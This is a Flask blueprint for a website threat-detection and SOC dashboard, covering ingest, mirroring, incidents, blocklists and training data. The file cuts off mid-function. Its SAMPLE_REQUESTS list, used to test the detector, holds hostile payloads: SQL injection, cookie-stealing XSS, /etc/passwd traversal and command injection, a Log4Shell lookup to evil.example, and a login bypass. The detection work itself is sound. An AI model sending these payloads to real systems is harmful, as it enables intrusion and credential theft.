"""Flask blueprint: website-traffic ingest, SOC dashboard API, response actions, pages."""
from __future__ import annotations

import base64
import hmac
import json
import threading
import time
from collections import OrderedDict
from typing import Any

from flask import Blueprint, Response, current_app, g, jsonify, render_template, request, session

from src.config import settings
from src.security import (
    can_access_site,
    has_role,
    parse_dashboard_users,
    resolve_client_ip,
    validate_base_url,
    validate_hostname,
    validate_ip_or_cidr,
    validate_site_name,
    verify_csrf_request,
    verify_user_password,
)
from src.web import custom_data as cd
from src.web import response as resp
from src.web import storage_web as sw
from src.web.detector import PLAYBOOKS, get_detector, load_metadata
from src.web.http_event import from_dict, parse_log_line
from src.web.intel import get_intel
from src.web.pipeline import get_pipeline

bp = Blueprint("web", __name__)
MAX_BATCH = 1000
MAX_MIRROR_BODY = 64 * 1024
_MAX_SITE_CACHE = 1000
_SITE_CACHE_TTL_S = 30.0
_SITE_CACHE: "OrderedDict[str, tuple[float, dict[str, Any] | None]]" = OrderedDict()
_SITE_CACHE_LOCK = threading.Lock()
_DASHBOARD_USERS = parse_dashboard_users(settings.dashboard_users)

_EXACT_AUTH_EXEMPT = frozenset({
    "/health",
    "/mirror",
    "/api/v1/ingest",
    "/api/v1/ingest/logs",
    "/api/v1/blocklist.txt",
    "/api/v1/blocklist.nginx",
    "/api/v1/blocklist.apache",
})

SAMPLE_REQUESTS = [
    {"method": "GET", "url": "/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--", "client_ip": "203.0.113.50", "label": "SQL injection (UNION)"},
    {"method": "GET", "url": "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", "client_ip": "203.0.113.51", "label": "Reflected XSS"},
    {"method": "GET", "url": "/download?file=../../../../etc/passwd", "client_ip": "203.0.113.52", "label": "Path traversal"},
    {"method": "GET", "url": "/ping?host=8.8.8.8;cat%20/etc/passwd", "client_ip": "203.0.113.53", "label": "Command injection"},
    {"method": "GET", "url": "/", "client_ip": "203.0.113.54", "headers": {"user-agent": "${jndi:ldap://evil.example/a}"}, "label": "Log4Shell"},
    {"method": "GET", "url": "/.env", "client_ip": "203.0.113.55", "headers": {"user-agent": "sqlmap/1.7"}, "label": "Scanner + sensitive file"},
    {"method": "POST", "url": "/login", "client_ip": "198.51.100.7", "headers": {"content-type": "application/x-www-form-urlencoded"}, "body": "username=admin%27%20OR%20%271%27%3D%271&password=x", "label": "Login bypass"},
    {"method": "GET", "url": "/products?id=42&color=red", "client_ip": "198.51.100.20", "label": "Normal request (should stay clean)"},
    {"method": "POST", "url": "/contact", "client_ip": "198.51.100.21", "headers": {"content-type": "application/x-www-form-urlencoded"}, "body": "name=Patrick+O%27Brien&message=Looking+for+the+union+station+schedule", "label": "Hard negative: apostrophe + 'union' (should stay clean)"},
]


# ------------------------------------------------------------------ helpers ---
def _client_ip() -> str:
    trusted = current_app.config.get("SOC_TRUSTED_NETS", ())
    return resolve_client_ip(request.remote_addr, request.headers, trusted, trust_hops=settings.trusted_proxy_hops)


def _rate_limit(limiter_key: str = "SOC_LIMITER", suffix: str = ""):
    lim = current_app.config.get(limiter_key)
    if lim is None:
        return None
    key = _client_ip() + (f":{suffix}" if suffix else "")
    allowed, retry_after = lim.allow(key)
    if not allowed:
        resp_obj = jsonify({"success": False, "error": f"Rate limit exceeded. Retry in {retry_after}s."})
        resp_obj.status_code = 429
        resp_obj.headers["Retry-After"] = str(retry_after)
        return resp_obj
    return None


def _api_key() -> str | None:
    k = request.headers.get("X-Api-Key")
    if k:
        return k.strip()
    auth = request.headers.get("Authorization", "")
    if auth.startswith("Bearer "):
        token = auth[7:].strip()
        if token:
            return token
    if settings.allow_query_api_key:
        qk = request.args.get("key")
        if qk:
            return qk.strip()
    return None


def _site() -> dict[str, Any] | None:
    key = _api_key()
    if not key:
        return None
    now = time.time()
    with _SITE_CACHE_LOCK:
        hit = _SITE_CACHE.get(key)
        if hit and now - hit[0] < _SITE_CACHE_TTL_S:
            _SITE_CACHE.move_to_end(key)
            return hit[1]
    site = sw.site_for_key(key)
    with _SITE_CACHE_LOCK:
        if len(_SITE_CACHE) >= _MAX_SITE_CACHE:
            _SITE_CACHE.popitem(last=False)
        _SITE_CACHE[key] = (now, site)
    return site


def _invalidate_site_cache() -> None:
    with _SITE_CACHE_LOCK:
        _SITE_CACHE.clear()


def _need_key():
    site = _site()
    if not site:
        return None, (jsonify({"success": False, "error": "Missing or invalid API key (X-Api-Key header)."}), 401)
    return site, None


def _csrf_guard():
    ok, msg = verify_csrf_request(request, session, settings.trusted_hosts)
    if not ok:
        return jsonify({"success": False, "error": msg}), 403
    return None


def _require_role(min_role: str):
    user = getattr(g, "user_info", None)
    if user is None:
        return None  # auth disabled (single-trusted-local mode)
    if not has_role(user.get("role"), min_role):
        return _err(f"Insufficient role; requires '{min_role}'.", 403)
    return None


def _require_site_access(site_id: int | None):
    user = getattr(g, "user_info", None)
    if user is None:
        return None
    if not can_access_site(user, site_id):
        return _err("Forbidden: no access to requested site.", 403)
    return None


def _actor() -> str:
    return getattr(g, "actor", "analyst")


def _ok(**kw):
    return jsonify({"success": True, **kw})


def _err(msg: str, code: int = 400):
    return jsonify({"success": False, "error": msg}), code


def _base_url() -> str:
    if settings.public_base_url:
        validated = validate_base_url(settings.public_base_url)
        if validated:
            return validated
    validated = validate_base_url(request.host_url.rstrip("/"), settings.trusted_hosts)
    if validated:
        return validated
    return f"http://{settings.host}:{settings.port}"


def _int_param(raw: Any, default: int, min_val: int, max_val: int, name: str) -> int:
    if raw is None or raw == "":
        return default
    try:
        v = int(raw)
    except (TypeError, ValueError) as exc:
        raise ValueError(f"{name} must be an integer.") from exc
    return max(min_val, min(v, max_val))


def _site_arg() -> int | None:
    v = request.args.get("site")
    if not v:
        return None
    if not v.isdigit():
        return None
    return int(v)


def _since_arg() -> float | None:
    try:
        v = float(request.args.get("since_ts", 0) or 0)
    except ValueError:
        return None
    return v if v > 0 else None


@bp.before_app_request
def optional_password_gate():
    """Supports:
    1) No auth (default when DASHBOARD_USERS and DASHBOARD_PASSWORD are empty; bind to 127.0.0.1).
    2) Multi-user RBAC via DASHBOARD_USERS (roles: admin, analyst, viewer + per-site scoping).
    3) Single-password HTTP Basic auth via DASHBOARD_PASSWORD (UTF-8 safe constant-time compare).
    """
    g.user_info = None
    g.actor = "local-analyst"

    users = parse_dashboard_users(settings.dashboard_users) if settings.dashboard_users else _DASHBOARD_USERS
    pw_global = settings.dashboard_password
    if not users and not pw_global:
        return None

    p = request.path
    if p in _EXACT_AUTH_EXEMPT or p.startswith("/mirror/") or p.startswith("/static/"):
        return None

    hdr = request.headers.get("Authorization", "")
    if hdr.startswith("Basic "):
        try:
            decoded = base64.b64decode(hdr[6:], validate=True).decode("utf-8")
            username, sep, pw = decoded.partition(":")
            if sep:
                if users:
                    rec = users.get(username)
                    if rec and verify_user_password(rec, pw):
                        g.user_info = rec
                        g.actor = username
                        return None
                elif pw_global and hmac.compare_digest(pw.encode("utf-8"), pw_global.encode("utf-8")):
                    g.user_info = {"username": username or "soc", "role": "admin", "sites": None}
                    g.actor = username or "soc"
                    return None
        except Exception:  # noqa: BLE001
            pass

    # Rate limit failed auth attempts per client IP
    lim = _rate_limit("SOC_AUTH_LIMITER", suffix="auth_fail")
    if lim is not None:
        return lim
    return Response("Authentication required", 401, {"WWW-Authenticate": 'Basic realm="AI threat detect"'})


# -------------------------------------------------------------------- ingest ---
@bp.route("/api/v1/ingest", methods=["POST"])
def ingest():
    if (lim := _rate_limit("SOC_INGEST_LIMITER", suffix="ingest")):
        return lim
    site, bad = _need_key()
    if bad:
        return bad
    raw = request.get_data(cache=False)
    try:
        stripped = raw.lstrip()
        is_ndjson = request.mimetype == "application/x-ndjson"
        if is_ndjson:
            items = [json.loads(ln) for ln in raw.decode("utf-8", "replace").splitlines() if ln.strip()]
        else:
            try:
                data = json.loads(raw or b"null")
                items = data.get("events", [data]) if isinstance(data, dict) else data
            except ValueError:
                # Fallback to NDJSON when JSON object parsing fails and multiple lines start with '{'
                if stripped.startswith(b"{") and b"\n" in stripped:
                    items = [json.loads(ln) for ln in raw.decode("utf-8", "replace").splitlines() if ln.strip()]
                else:
                    raise
    except ValueError:
        return _err('Body must be JSON: one event, a list, {"events": [...]}, or NDJSON.')
    if not isinstance(items, list) or not items:
        return _err("No events supplied.")
    if len(items) > MAX_BATCH:
        return _err(f"Max {MAX_BATCH} events per call.", 413)
    events = [from_dict(i, source="api") for i in items if isinstance(i, dict)]
    skipped = len(items) - len(events)
    if not events:
        return _err("No valid event objects supplied.")
    ok, dropped = get_pipeline().submit(site, events)
    return jsonify({"success": True, "accepted": ok, "dropped": dropped, "skipped": skipped}), 202 if not dropped else 503


@bp.route("/api/v1/ingest/logs", methods=["POST"])
def ingest_logs():
    if (lim := _rate_limit("SOC_INGEST_LIMITER", suffix="ingest_logs")):
        return lim
    site, bad = _need_key()
    if bad:
        return bad
    max_lines = MAX_BATCH * 5
    lines = request.get_data(cache=False).decode("utf-8", "replace").splitlines()
    truncated = max(0, len(lines) - max_lines)
    lines = lines[:max_lines]
    events = [e for e in (parse_log_line(ln, source="log") for ln in lines) if e]
    ok, dropped = get_pipeline().submit(site, events)
    code = 503 if dropped else 202
    return jsonify({
        "success": True,
        "accepted": ok,
        "dropped": dropped,
        "unparsed": len(lines) - len(events),
        "truncated": truncated,
    }), code


@bp.route("/mirror", defaults={"sub": ""}, methods=["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS", "TRACE"])
@bp.route("/mirror/<path:sub>", methods=["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS", "TRACE"])
def mirror(sub: str):
    """nginx `mirror` target: receives a copy of the site's request. Always answers fast."""
    if (lim := _rate_limit("SOC_INGEST_LIMITER", suffix="mirror")):
        return lim
    site = _site()
    if not site:
        return Response(status=401)
    h = request.headers
    target = h.get("X-Original-URI") or (
        "/" + sub + ("?" + request.query_string.decode("latin-1") if request.query_string else "")
    )
    headers = {
        k.lower(): v for k, v in h.items()
        if k.lower() not in {"x-api-key", "x-original-uri", "x-original-host", "x-original-method",
                             "host", "content-length", "connection", "x-real-ip"}
    }
    if h.get("X-Original-Host"):
        headers["host"] = h["X-Original-Host"]
    body = request.stream.read(MAX_MIRROR_BODY) if request.method in ("POST", "PUT", "PATCH", "DELETE") else b""
    peer = request.remote_addr or ""
    trusted = current_app.config.get("SOC_TRUSTED_NETS", ())
    # For /mirror (authenticated via site API key), honor X-Real-IP from the site's nginx mirror
    # unless TRUSTED_PROXIES restricts which peers may supply forwarded IPs.
    if h.get("X-Real-IP") and (not trusted or resolve_client_ip(peer, h, trusted) != peer):
        client_ip = h.get("X-Real-IP")
    else:
        client_ip = _client_ip()
    ev = from_dict({
        "method": h.get("X-Original-Method") or request.method,
        "url": target,
        "headers": headers,
        "body": body.decode("latin-1"),
        "client_ip": client_ip,
    }, source="mirror")
    _, dropped = get_pipeline().submit(site, [ev])
    return Response(status=503 if dropped else 204)


# --------------------------------------------------------------- dashboard API ---
@bp.route("/api/v1/web/map/world.json")
def world_map():
    f = settings.data_dir / "map" / "world.json"
    if not f.exists():
        return _err("Map data not fetched yet (run: python -m src.deploy).", 404)
    return Response(f.read_bytes(), mimetype="application/json", headers={"Cache-Control": "public, max-age=86400"})


@bp.route("/api/v1/web/health")
def health():
    det = get_detector()
    return _ok(
        pipeline=get_pipeline().stats(),
        model=load_metadata(),
        detector_ready=det.ready,
        integrity_error=det.integrity_error,
        intel_feeds=get_intel().feed_status(),
    )


@bp.route("/api/v1/web/intel/status")
def intel_status():
    intel = get_intel()
    return _ok(has_geo=intel.has_geo, has_reputation=intel.has_reputation, feeds=intel.feed_status(),
               abuseipdb_enabled=intel.abuseipdb_enabled)


@bp.route("/api/v1/web/overview")
def overview():
    if (lim := _rate_limit(suffix="web_read")):
        return lim
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    try:
        minutes = _int_param(request.args.get("minutes"), 60, 5, 1440, "minutes")
    except ValueError as exc:
        return _err(str(exc))
    data = sw.overview(sid, minutes, _since_arg())
    cn = get_intel().countries
    return _ok(**data, country_names={o["country"]: cn.get(o["country"], {}) for o in data["origins"]},
               pipeline=get_pipeline().stats())


@bp.route("/api/v1/web/events")
def events():
    if (lim := _rate_limit(suffix="web_read")):
        return lim
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    a = request.args
    try:
        since_id = _int_param(a.get("since_id"), 0, 0, 10**12, "since_id")
        limit = _int_param(a.get("limit"), 100, 1, 500, "limit")
        before_id = _int_param(a.get("before_id"), 0, 0, 10**12, "before_id") or None
    except ValueError as exc:
        return _err(str(exc))
    rows = sw.list_events(
        sid,
        since_id=since_id,
        min_severity=a.get("min_severity"),
        category=a.get("category") or None,
        threats_only=a.get("threats_only") == "1",
        status=a.get("status") or None,
        ip=a.get("ip") or None,
        q=(a.get("q") or "")[:100] or None,
        limit=limit,
        before_id=before_id,
        verdict=a.get("verdict") or None,
        since_ts=_since_arg(),
        kind=a.get("kind") or None,
        ascending=a.get("order") == "asc",
    )
    return _ok(events=rows)


@bp.route("/api/v1/web/events/hidden")
def events_hidden():
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    try:
        ts = float(request.args.get("before_ts", 0))
    except ValueError:
        return _err("before_ts must be a number.")
    return _ok(**sw.count_before(ts, sid))


@bp.route("/api/v1/web/events/<int:eid>/mark", methods=["POST"])
def event_mark(eid: int):
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("analyst")):
        return deny
    ev = sw.get_event(eid)
    if not ev:
        return _err("Event not found.", 404)
    if (deny := _require_site_access(ev["site_id"])):
        return deny
    d = request.get_json(silent=True) or {}
    if not isinstance(d, dict):
        return _err("JSON object expected.")
    try:
        r = sw.mark_event(eid, str(d.get("verdict", "")), actor=_actor())
    except ValueError as exc:
        return _err(str(exc))
    if r is None:
        return _err("Event not found.", 404)
    return _ok(**r, stats=sw.ai_stats(ev["site_id"]))


@bp.route("/api/v1/web/ai-stats")
def ai_stats():
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    return _ok(stats=sw.ai_stats(sid))


@bp.route("/api/v1/web/activity")
def activity():
    try:
        limit = _int_param(request.args.get("limit"), 12, 1, 100, "limit")
    except ValueError as exc:
        return _err(str(exc))
    user = getattr(g, "user_info", None)
    allowed_sites = user.get("sites") if user else None
    return _ok(activity=sw.list_activity(limit, allowed_sites=allowed_sites))


@bp.route("/api/v1/web/events/<int:eid>", methods=["GET", "PATCH"])
def event(eid: int):
    ev = sw.get_event(eid)
    if not ev:
        return _err("Event not found.", 404)
    if (deny := _require_site_access(ev["site_id"])):
        return deny
    if request.method == "PATCH":
        if (g_csrf := _csrf_guard()):
            return g_csrf
        if (deny := _require_role("analyst")):
            return deny
        d = request.get_json(silent=True) or {}
        if not isinstance(d, dict):
            return _err("JSON object expected.")
        try:
            if not sw.update_event(eid, d.get("status"), d.get("note"), d.get("feedback")):
                return _err("Event not found.", 404)
        except ValueError as exc:
            return _err(str(exc))
        return _ok()
    ev["intel"] = get_intel().lookup(ev.get("client_ip"))
    ev["playbook"] = (ev.get("request") or {}).get("playbook") or PLAYBOOKS.get(ev["category"], [])
    return _ok(event=ev)


@bp.route("/api/v1/web/attackers")
def attackers():
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    try:
        hours = _int_param(request.args.get("hours"), 24, 1, 720, "hours")
    except ValueError as exc:
        return _err(str(exc))
    rows = sw.attackers(sid, hours=hours)
    intel = get_intel()
    for r in rows:
        i = intel.lookup(r["ip"])
        r.update(
            country=i["country"], country_name=i["country_name"],
            reputation=i["reputation"], rep_reasons=i["reasons"],
            geo_precision=i.get("geo_precision", "approximate-country"),
        )
    return _ok(attackers=rows)


@bp.route("/api/v1/web/incidents")
def incidents():
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    return _ok(incidents=sw.list_incidents(sid, request.args.get("status") or None))


@bp.route("/api/v1/web/incidents/<int:iid>", methods=["GET", "PATCH"])
def incident(iid: int):
    inc = sw.get_incident(iid)
    if not inc:
        return _err("Incident not found.", 404)
    if (deny := _require_site_access(inc["site_id"])):
        return deny
    if request.method == "PATCH":
        if (g_csrf := _csrf_guard()):
            return g_csrf
        if (deny := _require_role("analyst")):
            return deny
        d = request.get_json(silent=True) or {}
        if not isinstance(d, dict):
            return _err("JSON object expected.")
        try:
            if not sw.update_incident(iid, d.get("status"), d.get("note")):
                return _err("Incident not found.", 404)
            if d.get("status"):
                sw.log_activity(
                    "incident",
                    f"{_actor()} set incident #{iid} to {str(d['status']).replace('_', ' ')}",
                    inc["site_id"], iid,
                )
        except ValueError as exc:
            return _err(str(exc))
        return _ok()
    inc["intel"] = get_intel().lookup(inc["client_ip"])
    seen, steps = set(), []
    for cat in inc["categories"]:
        for line in PLAYBOOKS.get(cat, [])[:2]:
            if line not in seen:
                seen.add(line)
                steps.append(line)
    inc["playbook"] = steps[:8]
    return _ok(incident=inc)


@bp.route("/api/v1/web/report.pdf")
def report_pdf():
    if (lim := _rate_limit(suffix="report")):
        return lim
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    from src.web.report import build_pdf
    try:
        hours = _int_param(request.args.get("hours"), 24, 1, 720, "hours")
    except ValueError as exc:
        return _err(str(exc))
    pdf, name = build_pdf(sid, hours)
    return Response(
        pdf, mimetype="application/pdf",
        headers={"Content-Disposition": f'attachment; filename="{name}"', "Cache-Control": "no-store"},
    )


@bp.route("/api/v1/web/report.json")
def report_json():
    if (lim := _rate_limit(suffix="report")):
        return lim
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    from src.web.report import build_json
    try:
        hours = _int_param(request.args.get("hours"), 24, 1, 720, "hours")
    except ValueError as exc:
        return _err(str(exc))
    return _ok(report=build_json(sid, hours))


@bp.route("/api/v1/web/report.csv")
def report_csv():
    if (lim := _rate_limit(suffix="report")):
        return lim
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    from src.web.report import build_csv
    try:
        hours = _int_param(request.args.get("hours"), 24, 1, 720, "hours")
    except ValueError as exc:
        return _err(str(exc))
    csv_text, name = build_csv(sid, hours)
    return Response(
        csv_text, mimetype="text/csv; charset=utf-8",
        headers={"Content-Disposition": f'attachment; filename="{name}"', "Cache-Control": "no-store"},
    )


@bp.route("/api/v1/web/notify")
def notify_status():
    from src.web.notify import get_notifier
    return _ok(notify=get_notifier().stats())


@bp.route("/api/v1/web/notify/test", methods=["POST"])
def notify_test():
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("admin")):
        return deny
    if (lim := _rate_limit(suffix="notify_test")):
        return lim
    from src.web.notify import channels, get_notifier
    if not any(channels().values()):
        return _err("No notification channel is configured. Set one in .env (see docs/INTEGRATION.md) and restart.")
    return _ok(results=get_notifier().send_test())


@bp.route("/api/v1/web/ip/<path:ip>")
def ip_info(ip: str):
    if (lim := _rate_limit(suffix="intel")):
        return lim
    validated = validate_ip_or_cidr(ip)
    if not validated or "/" in validated[0]:
        return _err("Not a valid IP address.")
    canon_ip = validated[0]
    info = get_intel().lookup(canon_ip)
    if request.args.get("deep") and get_intel().abuseipdb_enabled:
        if (deny := _require_role("analyst")):
            return deny
        info["abuseipdb"] = get_intel().abuseipdb(canon_ip)
    return _ok(intel=info, abuseipdb_enabled=get_intel().abuseipdb_enabled, has_geo=get_intel().has_geo)


@bp.route("/api/v1/web/block", methods=["POST"])
def block():
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("analyst")):
        return deny
    if (lim := _rate_limit(suffix="block")):
        return lim
    d = request.get_json(silent=True) or {}
    if not isinstance(d, dict):
        return _err("JSON object expected.")
    raw_sid = d.get("site_id")
    site_id: int | None = None
    if raw_sid is not None and raw_sid != "":
        try:
            site_id = int(raw_sid)
        except (TypeError, ValueError):
            return _err("site_id must be an integer.")
    if site_id is None and getattr(g, "user_info", None) and g.user_info.get("sites") is not None:
        return _err("Restricted users must specify an authorized site_id.", 403)
    if (deny := _require_site_access(site_id)):
        return deny
    try:
        raw_hours = d.get("hours")
        hours: int | None
        if raw_hours is None or raw_hours == "":
            hours = None
        else:
            hours = int(raw_hours)
        r = sw.add_block(str(d.get("ip", "")), str(d.get("reason") or "Blocked by SOC analyst"), site_id, hours)
    except (sw.BlockError, ValueError) as exc:
        return _err(str(exc))
    sw.bulk_update_ip(r["ip"], "investigating", site_id=site_id)
    sw.log_activity("block", f"{_actor()} blocked {r['ip']}: {str(d.get('reason') or 'analyst action')[:80]}", site_id)
    return _ok(block=r)


@bp.route("/api/v1/web/block/<path:ip>", methods=["DELETE"])
def unblock(ip: str):
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("analyst")):
        return deny
    validated = validate_ip_or_cidr(ip)
    if not validated or "/" in validated[0]:
        return _err("Not a valid IP address.")
    canon_ip = validated[0]
    sid = _site_arg()
    if sid is None and getattr(g, "user_info", None) and g.user_info.get("sites") is not None:
        return _err("Restricted users must specify an authorized ?site=<id>.", 403)
    if (deny := _require_site_access(sid)):
        return deny
    n = sw.remove_block(canon_ip, site_id=sid)
    sw.log_activity("unblock", f"{_actor()} unblocked {canon_ip}", sid)
    return _ok(removed=n)


@bp.route("/api/v1/web/blocklist")
def blocklist_json():
    sid = _site_arg()
    if (deny := _require_site_access(sid)):
        return deny
    blocks = sw.list_blocks(sid)
    return _ok(blocks=blocks, rules=resp.render_block_rules(b["ip"] for b in blocks))


@bp.route("/api/v1/blocklist.txt")
@bp.route("/api/v1/blocklist.nginx", defaults={"fmt": "nginx"})
@bp.route("/api/v1/blocklist.apache", defaults={"fmt": "apache"})
def blocklist_feed(fmt: str = "plain"):
    if (lim := _rate_limit("SOC_INGEST_LIMITER", suffix="blocklist")):
        return lim
    site, bad = _need_key()
    if bad:
        return bad
    ips = [b["ip"] for b in sw.list_blocks(site["id"])]
    return Response(resp.render_block_rules(ips)[fmt], mimetype="text/plain")


@bp.route("/api/v1/web/rules")
def rules_for_ip():
    raw_ips = [i.strip() for i in request.args.get("ips", "").split(",") if i.strip()][:200]
    valid_ips: list[str] = []
    rejected = 0
    for item in raw_ips:
        v = validate_ip_or_cidr(item)
        if v:
            valid_ips.append(v[0])
        else:
            rejected += 1
    return _ok(rules=resp.render_block_rules(valid_ips), rejected=rejected)


@bp.route("/api/v1/web/sites", methods=["GET", "POST"])
def sites():
    if request.method == "POST":
        if (g_csrf := _csrf_guard()):
            return g_csrf
        if (deny := _require_role("admin")):
            return deny
        d = request.get_json(silent=True) or {}
        if not isinstance(d, dict):
            return _err("JSON object expected.")
        name = validate_site_name(str(d.get("name") or ""))
        domain = validate_hostname(str(d.get("domain") or ""))
        if not name or not domain:
            return _err("Valid name and domain (RFC-1123 hostname) are required.")
        site, key = sw.create_site(name, domain)
        sw.log_activity("site", f"{_actor()} connected site {name} ({domain})", site["id"])
        return _ok(site=site, api_key=key, note="Copy this key now: it is shown once and only its hash is stored.")
    all_sites = sw.list_sites()
    user = getattr(g, "user_info", None)
    if user and user.get("sites") is not None:
        all_sites = [s for s in all_sites if s["id"] in user["sites"]]
    return _ok(sites=all_sites)


@bp.route("/api/v1/web/sites/<int:sid>", methods=["DELETE"])
def site_delete(sid: int):
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("admin")):
        return deny
    sw.delete_site(sid)
    _invalidate_site_cache()
    get_pipeline().evict_site(sid)
    sw.log_activity("site", f"{_actor()} disconnected site #{sid}", sid)
    return _ok()


@bp.route("/api/v1/web/integration")
def integration():
    raw_domain = request.args.get("domain", "xyz.com")
    domain = validate_hostname(raw_domain) or "xyz.com"
    base = _base_url()
    return _ok(nginx=resp.nginx_mirror_config(base, domain), apache=resp.apache_config(base), base_url=base)


@bp.route("/api/v1/web/analyze", methods=["POST"])
def analyze():
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (lim := _rate_limit(suffix="analyze")):
        return lim
    d = request.get_json(silent=True)
    if not isinstance(d, dict):
        return _err("JSON object expected.")
    v = get_detector().analyze_one(from_dict(d))
    return _ok(verdict=v.as_dict(), playbook=PLAYBOOKS.get(v.category, []))


@bp.route("/api/v1/web/test-attack", methods=["POST"])
def test_attack():
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("analyst")):
        return deny
    if (lim := _rate_limit(suffix="test_attack")):
        return lim
    sid = (request.get_json(silent=True) or {}).get("site_id")
    site = next((s for s in sw.list_sites() if s["id"] == sid and s["active"]), None)
    if not site:
        return _err("Unknown site.", 404)
    if (deny := _require_site_access(site["id"])):
        return deny
    events = [from_dict({**s, "host": site["domain"]}, source="test") for s in SAMPLE_REQUESTS]
    rows = get_pipeline().process_sync(site, events)
    return _ok(submitted=len(events), stored=len(rows))


# ---------------------------------------------------------------------- pages ---
def _visible_sites() -> list[dict[str, Any]]:
    all_sites = sw.list_sites()
    user = getattr(g, "user_info", None)
    if user and user.get("sites") is not None:
        return [s for s in all_sites if s["id"] in user["sites"]]
    return all_sites


@bp.route("/")
@bp.route("/traffic")
def traffic_page():
    return render_template("traffic.html", active_page="traffic", sites=_visible_sites(), categories=sorted(PLAYBOOKS))


@bp.route("/requests")
def requests_page():
    return render_template("requests.html", active_page="requests", sites=_visible_sites(), categories=sorted(PLAYBOOKS))


@bp.route("/help")
def help_page():
    return render_template("help.html", active_page="help", sites=_visible_sites(), base_url=_base_url())


@bp.route("/incidents")
def incidents_page():
    return render_template("incidents.html", active_page="incidents", sites=_visible_sites())


@bp.route("/attackers")
def attackers_page():
    return render_template("attackers.html", active_page="attackers", sites=_visible_sites())


@bp.route("/api/v1/web/custom-data", methods=["GET", "POST"])
def custom_data():
    if request.method == "POST":
        if (g_csrf := _csrf_guard()):
            return g_csrf
        if (deny := _require_role("analyst")):
            return deny
        if (lim := _rate_limit(suffix="custom_data_write")):
            return lim
        d = request.get_json(silent=True)
        if not isinstance(d, dict):
            return _err("JSON object expected.")
        mode = str(d.get("mode") or "single").strip().lower()
        try:
            if mode == "bulk":
                text = d.get("text")
                if not isinstance(text, str) or not text.strip():
                    return _err("Paste at least one request line or payload.")
                if len(text.encode("utf-8", "replace")) > cd.MAX_UPLOAD_BYTES:
                    return _err("Bulk input exceeds maximum size (2 MB).", 413)
                parsed, skipped = cd.parse_bulk_text(
                    text,
                    default_label=d.get("label", 1),
                    default_family=str(d.get("family") or "anomalous"),
                    default_method=str(d.get("method") or "GET"),
                    default_note=str(d.get("note") or ""),
                    fmt=str(d.get("format") or "auto"),
                )
                if not parsed:
                    return _err("No valid rows could be parsed from the input.")
                res = cd.add_entries(parsed, actor=_actor())
                res["skipped"] = skipped
            else:
                res = cd.add_entries([d], actor=_actor())
        except ValueError as exc:
            return _err(str(exc))
        meta = load_metadata()
        stats = cd.custom_stats(
            last_trained_at=meta.get("trained_at"),
            trained_custom_count=meta.get("analyst_custom_rows"),
        )
        if res["added"]:
            sw.log_activity(
                "custom_data",
                f"{_actor()} added {res['added']} training sample(s) to {res['path']}",
                None,
            )
        return _ok(**res, stats=stats)

    if (lim := _rate_limit(suffix="web_read")):
        return lim
    a = request.args
    try:
        limit = _int_param(a.get("limit"), 200, 1, 500, "limit")
        offset = _int_param(a.get("offset"), 0, 0, 100000, "offset")
    except ValueError as exc:
        return _err(str(exc))
    listing = cd.list_entries(
        label=a.get("label") or None,
        family=a.get("family") or None,
        q=(a.get("q") or "")[:100] or None,
        limit=limit,
        offset=offset,
    )
    meta = load_metadata()
    stats = cd.custom_stats(
        last_trained_at=meta.get("trained_at"),
        trained_custom_count=meta.get("analyst_custom_rows"),
    )
    return _ok(**listing, stats=stats, model=meta)


@bp.route("/api/v1/web/custom-data/upload", methods=["POST"])
def custom_data_upload():
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("analyst")):
        return deny
    if (lim := _rate_limit(suffix="custom_data_write")):
        return lim
    f = request.files.get("file")
    if f is None or not f.filename:
        return _err("Select a .txt, .csv, or .jsonl file to upload.")
    from pathlib import Path
    ext = Path(f.filename).suffix.lower()
    if ext not in cd.ALLOWED_UPLOAD_EXTS:
        return _err("Unsupported file type. Allowed: .txt, .csv, .jsonl, .ndjson.")
    raw = f.stream.read(cd.MAX_UPLOAD_BYTES + 1)
    if len(raw) > cd.MAX_UPLOAD_BYTES:
        return _err("File exceeds maximum allowed size (2 MB).", 413)
    text = raw.decode("utf-8", "replace")
    fmt_map = {".csv": "csv", ".jsonl": "jsonl", ".ndjson": "jsonl", ".txt": "auto"}
    try:
        parsed, skipped = cd.parse_bulk_text(
            text,
            default_label=request.form.get("label", "1"),
            default_family=request.form.get("family", "anomalous"),
            default_method=request.form.get("method", "GET"),
            default_note=request.form.get("note", ""),
            fmt=fmt_map.get(ext, "auto"),
        )
        if not parsed:
            return _err("No valid rows found in uploaded file.")
        res = cd.add_entries(parsed, actor=_actor())
        res["skipped"] = skipped
    except ValueError as exc:
        return _err(str(exc))
    meta = load_metadata()
    stats = cd.custom_stats(
        last_trained_at=meta.get("trained_at"),
        trained_custom_count=meta.get("analyst_custom_rows"),
    )
    if res["added"]:
        sw.log_activity(
            "custom_data",
            f"{_actor()} uploaded {res['added']} training sample(s) from {ext} file",
            None,
        )
    return _ok(**res, stats=stats)


@bp.route("/api/v1/web/custom-data/<entry_id>", methods=["DELETE"])
def custom_data_delete(entry_id: str):
    if (g_csrf := _csrf_guard()):
        return g_csrf
    if (deny := _require_role("analyst")):
        return deny
    if (lim := _rate_limit(suffix="custom_data_write")):
        return lim
    try:
        removed = cd.delete_entry(entry_id)
    except ValueError as exc:
        return _err(str(exc))
    if not removed:
        return _err("Entry not found.", 404)
    meta = load_metadata()
